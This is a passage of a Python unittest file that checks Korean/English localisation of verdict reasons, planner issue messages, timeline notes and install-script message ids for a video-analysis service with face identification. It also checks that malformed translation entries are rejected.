        from tasks import worker as W
        buf, old, order = io.StringIO(), W._OUT, W.topo_order
        W._OUT, W.topo_order = buf, (lambda plan: [n["node_id"] for n in plan["nodes"]])   # the upstream blocks are treated as already run (their ports are filled)
        try:
            r.run()
        finally:
            W._OUT, W.topo_order = old, order
        return [json.loads(x) for x in buf.getvalue().splitlines()]

    def answer_runner(self):
        """Ports holding the reasons of reference image · identity recognition · parent verdicts → a plan with only output.answer (other blocks are treated as already run)"""
        import numpy as np
        from tasks import identity as idn
        from tasks.worker import Runner
        e = lambda a, ap, b, bp: {"from": {"node_id": a, "port": ap}, "to": {"node_id": b, "port": bp}}   # noqa: E731
        exa = {"node_id": "exa", "block": "attribute.example", "model": self.M,
               "params": {"role_id": "p", "condition_id": "ex", "attribute": "example", "operator": "equals", "true_min": 0.55, "false_max": 0.45, "margin": 0.15}}
        r0 = Runner({"plan": {"nodes": [exa], "edges": [e("det", "objects", "exa", "objects")]}, "run_id": "r0", "input": {}, "evidence_dir": str(self.root / "ev0")})
        r0.ports[("det", "objects")] = [{"object_id": f"p_{k}", "role_id": "p", "frame_ref": self.FR, "score": v, "similarity": v} for k, v in ((1, 0.53), (2, 0.47))]
        r0.b_attribute_example(exa)
        idf = {"node_id": "idf", "block": "identity.face", "model": idn.model_ref("recognizer"),
               "params": {"role_id": "p", "condition_id": "who", "attribute": "identity", "operator": "equals", "person_id": "person_0123456789ab",
                          "references": [{"ref_id": "ref_1", "image_sha256": "0" * 64}], "true_min": 0.42, "false_max": 0.25, "face_min_px": 32}}
        r1 = Runner({"plan": {"nodes": [idf], "edges": [e("src", "frame", "idf", "frame"), e("trk", "objects", "idf", "objects")]}, "run_id": "r1", "input": {},
                     "evidence_dir": str(self.root / "ev1"), "identity": {"person_id": "person_0123456789ab", "refs": []}})
        v = lambda *x: {"emb": np.asarray(x, np.float32) / np.linalg.norm(x)}   # noqa: E731
        r1._face_ctx = (None, np.asarray([[1.0, 0.0, 0.0]], np.float32), idn)
        r1.ports[("src", "frame")] = {"video": {"fps": 10}, "ref": self.FR}
        r1.ports[("trk", "objects")] = [{"object_id": "p_3", "role_id": "p", "frame_ref": self.FR, "_faces": [v(1, 0.2, 0), v(1, 0.5, 0)]},
                                        {"object_id": "p_4", "role_id": "p", "frame_ref": self.FR, "_faces": [], "_face_small": 4}]
        r1.b_identity_face(idf)
        attrs = r0.ports[("exa", "attributes")] + r1.ports[("idf", "attributes")]
        mp = {"node_id": "m", "block": "match.parent", "params": {"role_id": "p", "child_kind": "plate", "self_conditions": ["ex"], "self_text_conditions": [], "child_conditions": [],
                                                                  "match": {"semantics": "strict", "expr": {"op": "condition", "condition_id": "ex"}}}}
        r2 = Runner({"plan": {"nodes": [mp], "edges": [e("par", "objects", "m", "objects"), e("at", "attributes", "m", "attributes")]}, "run_id": "r2", "input": {},
                     "evidence_dir": str(self.root / "ev2")})
        r2.ports[("par", "objects")] = [{"object_id": f"p_{k}", "role_id": "p", "label": "person", "bbox": [0, 0, 10, 10], "score": 0.9, "model_ref": self.M, "frame_ref": self.FR}
                                        for k in (1, 2, 3, 4)]
        r2.ports[("at", "attributes")] = attrs
        r2.b_match_parent(mp)
        oref = lambda oid: {"input_id": "in_i18n", "frame_index": 0, "object_id": oid}   # noqa: E731
        edges = [e("dedup", "objects", "out", "parents"), e("pmatch", "predicates", "out", "predicates"), e("attr", "attributes", "out", "attributes"),
                 e("cnt", "count", "out", "count")]
        r = Runner({"plan": {"nodes": [{"node_id": "out", "block": "output.answer", "params": {}}], "edges": edges}, "run_id": "run_i18n_reasons", "input": {},
                    "evidence_dir": str(self.root / "evidence")})
        r.ports[("dedup", "objects")] = r2.ports[("par", "objects")]
        r.ports[("pmatch", "predicates")] = r2.ports[("m", "predicates")]
        r.ports[("attr", "attributes")] = [dict(a, object_ref=oref(a["object_id"])) for a in attrs]
        r.ports[("cnt", "count")] = {"role_id": "p", "scope": "frame", "value": 1, "frame_ref": self.FR}
        return r

    def test_the_worker_sends_korean_text_and_the_numbers_on_their_own_line(self):
        from tasks import worker as W
        from tasks.service import TaskService
        lines = self.emitted(self.answer_runner())
        kinds = [x["type"] for x in lines]
        self.assertEqual(kinds[-2:], ["result", "reason_msgs"])                                     # the ids come separately after the result line
        items, msgs = lines[-2]["items"], lines[-1]["msgs"]
        reasons = {(i["kind"], i.get("object_ref", {}).get("object_id"), i.get("condition_id")): i["reason"] for i in items if "reason" in i}
        self.assertEqual(reasons[("attribute", "p_1", "ex")], KO["JudgmentReasonsFollowTheRequestLanguage.test_the_worker_sends_korean_text_and_the_numbers_on_their_own_line.1"])   # the original text as is
        self.assertEqual(reasons[("attribute", "p_3", "who")],
                         KO["JudgmentReasonsFollowTheRequestLanguage.test_the_worker_sends_korean_text_and_the_numbers_on_their_own_line.2"])
        self.assertTrue(reasons[("attribute", "p_4", "who")].startswith(KO["JudgmentReasonsFollowTheRequestLanguage.test_the_worker_sends_korean_text_and_the_numbers_on_their_own_line.3"]))
        paths = {f"items.{i}.reason" for i, it in enumerate(items) if "reason" in it} | {f"items.{i}.condition_results.{j}.reason" for i, it in enumerate(items)
                                                                                         for j, cr in enumerate(it.get("condition_results") or []) if "reason" in cr}
        self.assertEqual(set(msgs), paths)                                                           # an id for every reason spot
        for path, ent in msgs.items():
            text = i18n._slot({"items": items}, path)
            self.assertEqual(ent["src"], i18n.text_digest(text[0][text[1]]), path)
            self.assertNotIn("text.forms", json.dumps(ent["msg"]))                                   # the source text is not carried twice (only the other-language side)
        self.assertEqual(set(TaskService._reason_side(items, msgs)), paths)                         # the server accepts them all
        import io
        buf, old = io.StringIO(), W._OUT
        W._OUT = buf
        try:
            W.emit(type="node", node_id="x", state="succeeded", info={"note": i18n.forms(KO["JudgmentReasonsFollowTheRequestLanguage.test_the_worker_sends_korean_text_and_the_numbers_on_their_own_line.4"], i18n.Msg("run.reason.insufficient"))})   # a message that leaked in — as source text
        finally:
            W._OUT = old
        self.assertEqual(json.loads(buf.getvalue())["info"]["note"], KO["JudgmentReasonsFollowTheRequestLanguage.test_the_worker_sends_korean_text_and_the_numbers_on_their_own_line.5"])
        self.assertEqual(W._result_line({"items": [{"kind": "attribute", "reason": i18n.Msg("run.reason.insufficient")}], "evidence": []})[1], {})   # if it is not forms, text only

    def test_check_results_read_the_same_in_korean_as_their_sentence(self):
        """A planner check's Korean text (message — the interpreter's fix-up loop reads it) equals the Korean of its user sentence, which
        public_issue shows to readers in every language, so the loop and Korean readers get the same sentence. The formal style was once
        applied to the catalog and not to these tables."""
        from tasks import logic, planner
        cond = lambda cid: {"op": "condition", "condition_id": cid}                                    # noqa: E731
        deep = cond("c1")
        for _ in range(logic.MAX_DEPTH + 1):
            deep = {"op": "not", "arg": deep}
        expr = {"op": "all", "args": [cond("cx"), {"op": "at_least", "k": 3, "args": [cond("c1")]}, {"op": "xor"}, deep,
                                      {"op": "any", "args": [cond("c1")] * (logic.MAX_NODES + 1)}]}
        task = {"roles": [{"role_id": "a", "concept": "person", "parent_role_id": "zz"}, {"role_id": "a", "concept": "person"}],
                "conditions": [{"condition_id": "c1", "role_id": "nope"}, {"condition_id": "c1", "role_id": "a"}, {"condition_id": "c2", "role_id": "a"}],
                "match": {"semantics": "strict", "expr": expr}, "aggregate": {"of": "ghost"}, "output": {"role_id": "ghost2"},
                "inputs": [{"input_id": "in_gone", "kind": "image"}, {"input_id": "in_video", "kind": "image"}]}
        try:
            found = planner.task_issues(task, lambda iid: {"kind": "video"} if iid == "in_video" else None)
        except (KeyError, TypeError) as e:                                                             # the later checks need a fuller task
            self.fail(f"task_issues stopped on the probe task: {e!r}")
        codes = set()
        for x in found:
            if isinstance(x.get("_user"), i18n.Msg):
                codes.add(x["code"])
                self.assertEqual(x["message"], x["_user"].text("ko"), x["code"])
        self.assertTrue({"duplicate_role", "bad_parent_role", "duplicate_condition", "unknown_role", "bad_expression", "unused_condition",
                         "output_role_mismatch", "unused_role", "unknown_input", "input_kind_mismatch"} <= codes, codes)
        legacy = {"roles": [{"role_id": "a", "concept": "person"}], "conditions": [{"condition_id": "c1", "role_id": "a"}],
                  "match": {"semantics": "legacy_min_groups", "condition_ids": ["c1", "zz"], "min_true": 5},
                  "output": {"kind": "answer", "role_id": "a"}, "inputs": []}
        found = planner.task_issues(legacy, lambda iid: None)
        for x in found:
            if isinstance(x.get("_user"), i18n.Msg):
                codes.add(x["code"])
                self.assertEqual(x["message"], x["_user"].text("ko"), x["code"])
        self.assertTrue({"unknown_condition", "bad_min_true"} <= codes, codes)
        pairs = logic.expr_issue_pairs(expr, {"c1"})
        self.assertEqual(len(pairs), 5)                                                                 # unknown condition, at_least, unknown op, depth, size
        for ko, msg in pairs:
            self.assertEqual(ko, msg.text("ko"))

    def test_interpretation_gap_warnings_show_readers_the_sentence_not_the_fixup_instruction(self):
        """The omission checks write their Korean message as an instruction to the interpreter's fix-up loop (it stays so — measured wording);
        what goes out to readers (public_issue) is the user sentence in every language, Korean included."""
        from tasks import attributes, interpret as I, planner
        concept_word = next(iter(I.SPECIFIC_CONCEPT_WORDS))
        constraint_word = next(iter(I.CONSTRAINT_WORDS.values()))[0]
        attribute_word = next(w for t in attributes.VALUES.values() for w in t
                              if not w.isascii() and len(w) >= 2 and w not in I._SKIP_VALUE_WORDS and w not in I._BOOL_VALUES)
        color_word = next(w for w in attributes.COLOR if not w.isascii() and len(w) >= 2)
        found = []
        for word, check in ((concept_word, I.coverage_gaps), (constraint_word, I.coverage_gaps), (attribute_word, I.value_gaps), (color_word, I.value_gaps)):
            found += check({"request": word, "roles": [{"role_id": "p", "concept": "person"}], "conditions": [], "constraints": {}})
        found += I.grounding_issues({"request": concept_word, "conditions": [{"condition_id": "c1", "kind": "text", "value": "99XYZ"}]})
        ids = {x["_user"].id for x in found}
        self.assertTrue({"issue.concept_not_covered", "issue.constraint_not_covered", "issue.condition_not_covered", "issue.color_not_covered",
                         "issue.text_value_not_in_request"} <= ids, ids)
        for x in found:
            shown = planner.public_issue(x)["message"]
            self.assertEqual((shown.text("ko"), shown.text("en")), (x["_user"].text("ko"), x["_user"].text("en")), x["code"])
            self.assertNotEqual(shown.text("ko"), x["message"], x["code"])                              # the instruction stays with the interpreter
            self.assertTrue(x["message"].startswith((I.KO["value_gaps.1"], I.KO["grounding_issues.1"])), x["message"])
            self.assertNotIn(" — ", shown.text("ko"), x["code"])
        from tasks import service as S                                                                  # the service's feedback on the model's answer
        for key, table in (("interpret.feedback.json", "TaskService.interpret.1"), ("interpret.feedback.shape", "TaskService.interpret.2")):
            shown = planner.public_issue({"kind": key, "message": S.KO[table], "_user": i18n.Msg(key)})["message"]
            self.assertEqual(shown.text("ko"), i18n.t(key, lang="ko"))
            self.assertNotEqual(shown.text("ko"), S.KO[table], key)

    def test_the_worker_table_and_the_catalog_give_the_same_korean_for_the_color_reasons(self):
        """The worker builds the Korean side of a reason from its own table; the server keeps the reason id only when the catalog renders the
        same Korean (service._reason_side). The pixel-rule reason once drifted: the catalog was rewritten and the table was not."""
        from tasks import worker as W
        ratios = "{'black': 0.59, 'brown': 0.21}"
        desc = i18n.Msg("run.reason.part.color_ratios", ratios=ratios)
        ko_desc = W.KO["Runner.b_attribute_color.judge.2"] + ratios
        self.assertEqual(desc.text("ko"), ko_desc)
        self.assertEqual(i18n.Msg("run.reason.color_unmeasured", desc=desc).text("ko"), ko_desc + W.KO["Runner.b_attribute_color.judge.7"])
        unsure = (f"'black{W.KO['Runner.b_attribute_color.judge.3']}59%{W.KO['Runner.b_attribute_color.judge.4']}30%"
                  f"{W.KO['Runner.b_attribute_color.judge.5']}10%{W.KO['Runner.b_attribute_color.judge.6']}{ko_desc}")
        self.assertEqual(i18n.Msg("run.reason.color_unsure", label="black", share="59%", present_min="30%", absent_max="10%", desc=desc).text("ko"), unsure)

    def test_a_finished_run_answers_its_reasons_in_the_request_language(self):
        from tasks import contract
        from tasks.service import TaskService
        lines = self.emitted(self.answer_runner())
        items, msgs = lines[-2]["items"], lines[-1]["msgs"]
        rid = "run_i18n_reasons_ok"
        data = {"spec_version": contract.SPEC_VERSION["data"], "run_id": rid, "items": items}
        contract.validate("data", data)
        self.svc._finish(self.record(rid), "succeeded", result={"complete": True, "summary": KO["JudgmentReasonsFollowTheRequestLanguage.test_a_finished_run_answers_its_reasons_in_the_request_language.1"], "data": data, "evidence_ids": []},
                         reason_side=TaskService._reason_side(items, msgs))
        stored = self.svc.store.get_run(rid)
        self.assertEqual(stored["result"]["data"]["items"], items)                                  # the record is the source text the worker process sent, as is
        en, ko = self.shown("en", rid), self.shown("ko", rid)
        self.assertEqual(ko, stored)
        en_items = en["result"]["data"]["items"]
        contract.validate("data", en["result"]["data"])                                             # the English copy passes the Data contract too

        def strip(x):
            if isinstance(x, dict):
                return {k: strip(v) for k, v in x.items() if k != "reason"}
            return [strip(v) for v in x] if isinstance(x, list) else x
        self.assertEqual(strip(en_items), strip(items))                                              # codes · verdicts · counts · evidence unchanged
        en_reasons = [it["reason"] for it in en_items if "reason" in it] + [cr["reason"] for it in en_items for cr in it.get("condition_results") or [] if "reason" in cr]
        self.assertTrue(en_reasons and not any(HANGUL.search(x) for x in en_reasons), en_reasons)
        who = next(it for it in en_items if it.get("condition_id") == "who" and it["truth"] == "true")
        self.assertEqual(who["reason"], "2 of 2 face observation(s) reached the threshold 0.42 (highest 0.98). Face identification can be wrong — have a person check it directly.")
        listed = self.under("en", lambda: next(self.svc.shown_run(x) for x in self.svc.list_runs() if x["run_id"] == rid))
        self.assertEqual(listed, en)                                                                  # the list has the same text too
        self.assertEqual(self.under("ja", lambda: self.svc.shown_run(self.svc.get_run(rid)))["result"]["data"]["items"], en_items)   # English if missing in that language

    def test_reason_numbers_that_do_not_fit_are_dropped(self):
        from tasks.service import TaskService
        lines = self.emitted(self.answer_runner())
        items, msgs = lines[-2]["items"], lines[-1]["msgs"]
        good = TaskService._reason_side(items, msgs)
        who = next(f"items.{i}.reason" for i, it in enumerate(items) if it.get("condition_id") == "who" and it.get("reason_code") == "unverified_identity")
        unsure = next(f"items.{i}.reason" for i, it in enumerate(items) if it.get("reason_code") == "example_similarity_unsure")
        side = lambda m: TaskService._reason_side(items, m)   # noqa: E731
        num = who.split(".")[1]
        for bad_path in (f"items.0{num}.reason", f"items.{''.join(chr(0x660 + int(d)) for d in num)}.reason", who + " ", who.replace("items", "Items")):
            self.assertEqual(side({bad_path: msgs[who]}), {}, bad_path)                               # paths take ASCII integers only (leading zeros · other digit characters would become aliases of the same spot)
        self.assertEqual(side({who: {**msgs[who], "src": "0" * 16}}), {})                           # the fingerprint differs from the text at that spot
        twins = [f"items.{i}.reason" for i, it in enumerate(items) if it.get("reason_code") == "example_similarity_unsure"]
        other = next(t for t in twins[1:] if msgs[t]["src"] != msgs[twins[0]]["src"])
        self.assertEqual(side({twins[0]: msgs[other]}), {})                                           # same code · matching ids, but from another spot (fingerprint)
        self.assertEqual(side({who: {"msg": msgs[unsure]["msg"], "src": msgs[who]["src"]}}), {})   # the fingerprint matches but the id is of another reason — blocks a message missing the identity caution (id table)
        foreign = {"id": "run.reason.vote_unknown", "params": {"reason": {"$msg": msgs[unsure]["msg"]}, "tally": {"$msg": {"id": "identity.policy_text"}}}}
        self.assertEqual(side({unsure: {**msgs[unsure], "msg": foreign}}), {})                       # nested messages also take reason ids only
        self.assertEqual(side({who: {**msgs[who], "msg": {**msgs[who]["msg"], "default": "Match confirmed."}}}), {})   # an id carrying the original sentence (default)
        self.assertEqual(side({who: {**msgs[who], "msg": {"id": "identity.policy_text"}}}), {})   # an id that is not a reason
        part = "2"
        for _ in range(20):                                                                           # deep through value spots (not wrapping messages, but where the id table's depth limit does not look)
            part = {"$msg": {"id": "run.reason.part.median_of", "params": {"count": part}}}
        deep = {"id": "run.reason.example_similarity_unsure", "params": {"how": part, "sim": "0.53", "true_min": "0.55", "false_max": "0.45"}}
        self.assertEqual(side({unsure: {**msgs[unsure], "msg": deep}}), {})                           # too deep
        big = {"id": "run.reason.example_similarity_unsure", "params": {"how": "", "sim": "1" * 5000, "true_min": "0.55", "false_max": "0.45"}}
        self.assertEqual(side({unsure: {**msgs[unsure], "msg": big}}), {})                            # too big
        self.assertEqual((side(None), TaskService._reason_side(None, msgs), side({1: msgs[who]}), side({who: "x"})), ({}, {}, {}, {}))
        from unittest import mock
        with mock.patch.object(TaskService, "REASON_SIDE_MAX", 300):
            self.assertEqual(side(msgs), {})                                                          # over budget, none are kept (so they do not mix)
            with mock.patch("builtins.print", side_effect=BrokenPipeError("stderr gone")):
                self.assertEqual(side(msgs), {})                                                      # the same if the notification fails
        self.assertEqual(side(msgs), good)
        generic = {"msg": {"id": "run.reason.attribute_not_judged"}, "src": msgs[who]["src"]}
        self.assertEqual(side({who: generic}), {})                                                    # a generic replacement message is also blocked if its source text differs from the text at that spot (identity caution)
        def alone(code, d, korean=None):                                                              # keep the spot's text · fingerprint correct and break only one check — so it is not masked by another check
            k = korean if korean is not None else i18n.stored(d).text("ko")
            return TaskService._reason_side([{"kind": "attribute", "reason": k, "reason_code": "example_similarity_unsure"}],
                                            {"items.0.reason": {"msg": d, "src": i18n.text_digest(k)}})
        base = msgs[unsure]["msg"]
        self.assertEqual(len(alone("x", base)), 1)                                                    # a spot on its own — accepted
        self.assertEqual(alone("x", {"id": "run.reason.vote_unknown", "params": {"reason": {"$msg": base}, "tally": {"$msg": {"id": "identity.policy_text"}}}}), {})   # an outer id nested inside
        self.assertEqual(alone("x", {**base, "params": {**base["params"], "how": part}}), {})          # too deep
        self.assertEqual(alone("x", {**base, "params": {**base["params"], "sim": "1" * 5000}}), {})      # too big
        self.assertEqual(alone("x", {**base, "params": {**base["params"], "zz": "\udc80"}}), {})      # an unrecordable character in an unused value
        self.assertEqual(alone("x", msgs[other]["msg"], korean=i18n.stored(base).text("ko")), {})       # rendered in Korean it differs from the text at that spot (same code · fingerprint matches)
        plain = KO["JudgmentReasonsFollowTheRequestLanguage.test_reason_numbers_that_do_not_fit_are_dropped.1"]                                                          # the source text matches but the id cannot be used for that code — the id table blocks it (identity match has no generic message)
        odd = [{"kind": "attribute", "reason": plain, "reason_code": "unverified_identity"}, {"kind": "attribute", "reason": plain, "reason_code": "occluded"}]
        both = {f"items.{k}.reason": {"msg": {"id": "run.reason.attribute_not_judged"}, "src": i18n.text_digest(plain)} for k in (0, 1)}
        self.assertEqual(set(TaskService._reason_side(odd, both)), {"items.1.reason"})
        lone = {**msgs[who], "msg": {**msgs[who]["msg"], "params": {**msgs[who]["msg"]["params"], "best": "0.98\udc80"}}}
        self.assertEqual(side({who: lone}), {})                                                       # an unrecordable character (unpaired surrogate)
        rid = "run_i18n_reasons_lone"
        self.svc._put_run_msgs(rid, {"result.data.items.0.reason": {"msg": {"id": "run.reason.insufficient", "params": {"x": "\udc80"}}, "src": "0" * 16}})   # the run is unaffected even if the side file cannot be written
        self.assertFalse((self.svc.store.run_dir(rid) / "messages.json").exists())

    def test_reason_wordings_keep_their_direction(self):
        """English verdict-reason wording — the direction of a 'present' verdict · the (s) of observation counts · the majority-vote tail · the joining of OCR unreadable"""
        from tasks import worker as W
        r = W.Runner({"plan": {"nodes": [], "edges": []}, "run_id": "r", "input": {}, "evidence_dir": str(self.root / "ev_w"),
                      "calibration": {"targets": {"person": {"headwear": {"dataset": "pa100k", "labels": {"a hat or cap": {"true": {"state": "unreliable", "best_precision": 0.4}}}}}}}})
        _, why, _ = r._decide("person", "headwear", "a hat or cap", {"label": "a hat or cap", "prob": 0.9}, 0.5)
        self.assertEqual(i18n.other_side(why[1]).text("en"),
                         "Judgments that 'a hat or cap' applies fell short of the precision target in the pa100k measurement (best 0.4), so no true/false is given.")
        _, why, _ = r._decide("person", "top_color", "green", {"label": "green", "prob": 0.7}, 0.5)
        _, _, w = W.Runner._vote_cond({"condition_id": "c"}, [("true", ({"label": "green", "prob": 0.7}, 0.5), why)] * 3 + [("false", ({"label": "red", "prob": 0.6}, 0.5), None)])
        self.assertTrue(i18n.other_side(w[1]).text("en").endswith("4 observation(s): 3 true, 1 false, 0 unknown — decided by majority vote."))
        one = i18n.forms(KO["JudgmentReasonsFollowTheRequestLanguage.test_reason_wordings_keep_their_direction.1"], i18n.Msg("run.reason.ocr_none_read", reason="R", count="1"))
        self.assertEqual(i18n.other_side(one).text("en"), "R (observations read: 0 of 1)")            # reads naturally even with a single observation

    def test_show_keeps_the_stored_text_when_a_side_entry_is_broken(self):
        rec = {"result": {"data": {"items": [{"reason": KO["JudgmentReasonsFollowTheRequestLanguage.test_show_keeps_the_stored_text_when_a_side_entry_is_broken.1"]}, {"reason": KO["JudgmentReasonsFollowTheRequestLanguage.test_show_keeps_the_stored_text_when_a_side_entry_is_broken.2"]}, {"reason": KO["JudgmentReasonsFollowTheRequestLanguage.test_show_keeps_the_stored_text_when_a_side_entry_is_broken.3"]}, {"reason": KO["JudgmentReasonsFollowTheRequestLanguage.test_show_keeps_the_stored_text_when_a_side_entry_is_broken.4"]}]}}}
        ok = {"msg": {"id": "run.reason.insufficient"}, "src": i18n.text_digest(KO["JudgmentReasonsFollowTheRequestLanguage.test_show_keeps_the_stored_text_when_a_side_entry_is_broken.5"])}
        deep = {"id": "run.reason.vote_unknown", "params": {"reason": "x", "tally": "y"}}
        for _ in range(400):
            deep = {"id": "run.reason.vote_unknown", "params": {"reason": {"$msg": deep}, "tally": "y"}}
        side = {"result.data.items.0.reason": ok, "result.data.items.¹.reason": ok, "result.data.items.01.reason": ok,
                "result.data.items.1.reason": {"msg": deep, "src": i18n.text_digest(KO["JudgmentReasonsFollowTheRequestLanguage.test_show_keeps_the_stored_text_when_a_side_entry_is_broken.6"])},
                "result.data.items.2.reason": {"msg": {"id": "text.forms", "params": {"ko": KO["JudgmentReasonsFollowTheRequestLanguage.test_show_keeps_the_stored_text_when_a_side_entry_is_broken.7"], "other": ""}}, "src": i18n.text_digest(KO["JudgmentReasonsFollowTheRequestLanguage.test_show_keeps_the_stored_text_when_a_side_entry_is_broken.8"])},
                "result.data.items.9.reason": ok, "result.data.items.3.reason": "x"}
        out = i18n.show(rec, side=side, lang="en")
        self.assertEqual([x["reason"] for x in out["result"]["data"]["items"]], ["There is not enough evidence to decide.", KO["JudgmentReasonsFollowTheRequestLanguage.test_show_keeps_the_stored_text_when_a_side_entry_is_broken.9"], KO["JudgmentReasonsFollowTheRequestLanguage.test_show_keeps_the_stored_text_when_a_side_entry_is_broken.10"], KO["JudgmentReasonsFollowTheRequestLanguage.test_show_keeps_the_stored_text_when_a_side_entry_is_broken.11"]])
        self.assertEqual(i18n._slot(rec, "result.data.items.01.reason"), (None, None))

    def test_the_timeline_note_follows_the_request_language(self):
        from tasks import identity
        from tasks import worker as W
        self.assertEqual((i18n.Msg("run.timeline.identity_note").text("ko"), W._segments_note()), (identity.SEGMENTS_NOTE, identity.SEGMENTS_NOTE))
        rid = "run_i18n_timeline"
        run = self.record(rid)
        self.svc._finish(run, "succeeded", result={"complete": True, "summary": KO["JudgmentReasonsFollowTheRequestLanguage.test_the_timeline_note_follows_the_request_language.1"], "data": {"spec_version": "efantas.data/v0", "run_id": rid, "items": []}, "evidence_ids": []})
        tp = self.svc.store.run_dir(rid) / "timeline.json"
        for note, identity_obj, want_en in ((identity.SEGMENTS_NOTE, None, "Spans of the track fragments judged to be the reference person, joined in time"),
                                            (KO["JudgmentReasonsFollowTheRequestLanguage.test_the_timeline_note_follows_the_request_language.2"], None, KO["JudgmentReasonsFollowTheRequestLanguage.test_the_timeline_note_follows_the_request_language.3"]), (identity.SEGMENTS_NOTE, "identity", None)):
            body = {"run_id": rid, "identity": {"segments": [], "visible_s": 0, "note": note}} if identity_obj is None else {"run_id": rid, "identity": note}
            tp.write_text(json.dumps(body, ensure_ascii=False), encoding="utf-8")
            en = self.under("en", lambda: self.svc.timeline(rid))["timeline"]
            ko = self.under("ko", lambda: self.svc.timeline(rid))["timeline"]
            self.assertEqual(ko, body)
            self.assertEqual(en["identity"]["note"] if identity_obj is None else en, want_en if identity_obj is None else body)

    def test_reason_sentences_are_only_built_as_forms(self):
        """run.reason.* messages appear only as the second argument of i18n.forms(old Korean, message) or as values of other run.reason messages — that way the source text stays byte-identical even when the language file cannot be read"""
        import ast
        here = Path(i18n.__file__).resolve().parent
        bad, seen = [], 0
        for name in ("worker.py", "identity.py"):
            tree = ast.parse((here / name).read_text(encoding="utf-8"))
            parent = {}
            for n in ast.walk(tree):
                for ch in ast.iter_child_nodes(n):
                    parent[ch] = n
            is_reason = lambda n: (isinstance(n, ast.Call) and isinstance(n.func, ast.Attribute) and n.func.attr == "Msg" and n.args   # noqa: E731
                                   and isinstance(n.args[0], (ast.Constant, ast.IfExp)) and "run.reason." in ast.unparse(n.args[0]))
            for n in ast.walk(tree):
                if not is_reason(n):
                    continue
                seen += 1
                up = parent.get(n)
                while isinstance(up, ast.IfExp):                                                     # one branch of a conditional expression (a fragment · one of two)
                    up = parent.get(up)
                if isinstance(up, ast.Call) and isinstance(up.func, ast.Attribute) and up.func.attr == "forms" and len(up.args) == 2 and up.args[1] is not None \
                        and (up.args[1] is n or (isinstance(up.args[1], ast.IfExp) and n in (up.args[1].body, up.args[1].orelse))):
                    continue
                if isinstance(up, ast.keyword) and is_reason(parent.get(up)):
                    continue
                bad.append(f"{name}:{n.lineno} {ast.unparse(n)[:80]}")
        self.assertGreater(seen, 45)
        self.assertEqual(bad, [])

    def test_the_reason_table_names_every_sentence(self):
        from tasks import reason_ids
        ko, en = i18n.catalog("ko")["messages"], i18n.catalog("en")["messages"]
        ids = {k for k in ko if k.startswith("run.reason.")}
        named = set().union(*reason_ids.BY_CODE.values()) | reason_ids.WRAPPERS | reason_ids.PARTS | reason_ids.GENERIC
        self.assertEqual(ids, named)
        self.assertTrue(all(k in en for k in named))


class LanguageDataFiles(unittest.TestCase):
    """tasks.langdata: a missing or broken data file is a broken installation. It still raises (it is never replaced by an empty
    table), and the error names the file — the parser's own message has no path."""

    def test_a_missing_or_broken_file_names_itself(self):
        from unittest import mock
        from tasks import langdata
        with tempfile.TemporaryDirectory() as d:
            (Path(d) / "ko").mkdir()
            (Path(d) / "ko" / "broken.json").write_text('{"a": [1, 2', encoding="utf-8")
            with mock.patch.object(langdata, "LANG_DIR", Path(d)):
                langdata.load.cache_clear()
                try:
                    for name in ("broken", "missing"):
                        with self.assertRaises(RuntimeError) as cm:
                            langdata.load("ko", name)
                        self.assertIn(str(Path(d) / "ko" / f"{name}.json"), str(cm.exception))
                        self.assertIsInstance(cm.exception.__cause__, (ValueError, OSError))
                finally:
                    langdata.load.cache_clear()
        self.assertIsInstance(langdata.load("ko", "legacy"), dict)   # the real files load again afterwards


class InstallScriptSentences(unittest.TestCase):
    """The install scripts print their messages through deploy/pc_tools/say.py (msg / say <id> name=value …) and through i18n.t in their
    embedded Python. A mistyped id would print the raw id, a missing value a raw {name}: every id must be in the source and the
    English file, and every placeholder of its sentence must get a value at the call."""
    SCRIPTS = ("deploy/install_pc.sh", "deploy/pc_tools/provision_jetson.sh", "deploy/pc_tools/install_ops_service.sh", "deploy/pc_tools/install_ocr.sh")

    @staticmethod
    def shell_calls(text):
        """(line, id, value names) of each msg / say call: the names are the name=… words of that command (quotes and $(…) / ${…} followed)."""
        import re
        out = []
        for m in re.finditer(r"(?<![\w.-])(?:msg|say)[ \t]+([a-z_]+\.[a-z0-9_.]+)", text):
            names, depth, quote, i, word = set(), 0, None, m.end(), True
            while i < len(text):
                c = text[i]
                if c == "\\" and text[i + 1:i + 2] == "\n" and quote != "'":
                    i += 2                                            # a continued line is part of the same command
                    continue
                if quote:
                    if c == "\\" and quote == '"':
                        i += 2
                        continue
                    if c == quote:
                        quote = None
                elif c in "'\"":
                    quote = c
                elif c == "$" and text[i + 1:i + 2] in "({":
                    depth, i = depth + 1, i + 1
                elif c in ")}":
                    if depth == 0:
                        break                                         # the end of the $(…) this call sits in
                    depth -= 1
                elif depth == 0 and (c in ";|&\n" or c == "#" and text[i - 1] in " \t"):
                    break
                if depth == 0 and not quote and word:
                    w = re.match(r"([a-z_][a-z0-9_]*)=", text[i:])
                    if w:
                        names.add(w.group(1))
                word = c in " \t" and depth == 0 and not quote
                i += 1
            out.append((text.count("\n", 0, m.start()) + 1, m.group(1), names))
        return out

    @staticmethod
    def python_calls(text):
        """(line, id, value names) of each i18n.t("…") / i18n.Msg("…") call in the scripts' embedded Python (multi-line calls included)."""
        import ast
        import re
        out = []
        for m in re.finditer(r"i18n\.(?:t|Msg)\(", text):
            depth, j = 1, m.end()
            while j < len(text) and depth:
                depth += {"(": 1, ")": -1}.get(text[j], 0)
                j += 1
            call = ast.parse("f" + text[m.end() - 1:j], mode="eval").body
            first = call.args[0] if call.args else None
            if isinstance(first, ast.Constant) and isinstance(first.value, str):
                out.append((text.count("\n", 0, m.start()) + 1, first.value, {k.arg for k in call.keywords if k.arg}))
        return out

    def test_every_id_exists_and_every_placeholder_gets_a_value(self):
        root = Path(i18n.__file__).resolve().parents[3]
        ko, en = i18n.catalog("ko")["messages"], i18n.catalog("en")["messages"]
        problems, seen = [], 0
        for rel in self.SCRIPTS:
            text = (root / rel).read_text(encoding="utf-8")
            for line, mid, names in self.shell_calls(text) + self.python_calls(text):
                seen += 1
                if mid not in ko or mid not in en:
                    problems.append(f"{rel}:{line} id {mid!r} is not in ko.json and en.json")
                elif set(i18n._PLACE.findall(ko[mid])) - names:
                    problems.append(f"{rel}:{line} {mid!r} gets no value for {sorted(set(i18n._PLACE.findall(ko[mid])) - names)}")
        self.assertGreater(seen, 110)                                 # 120 ids when this test was written
        self.assertEqual(problems, [])

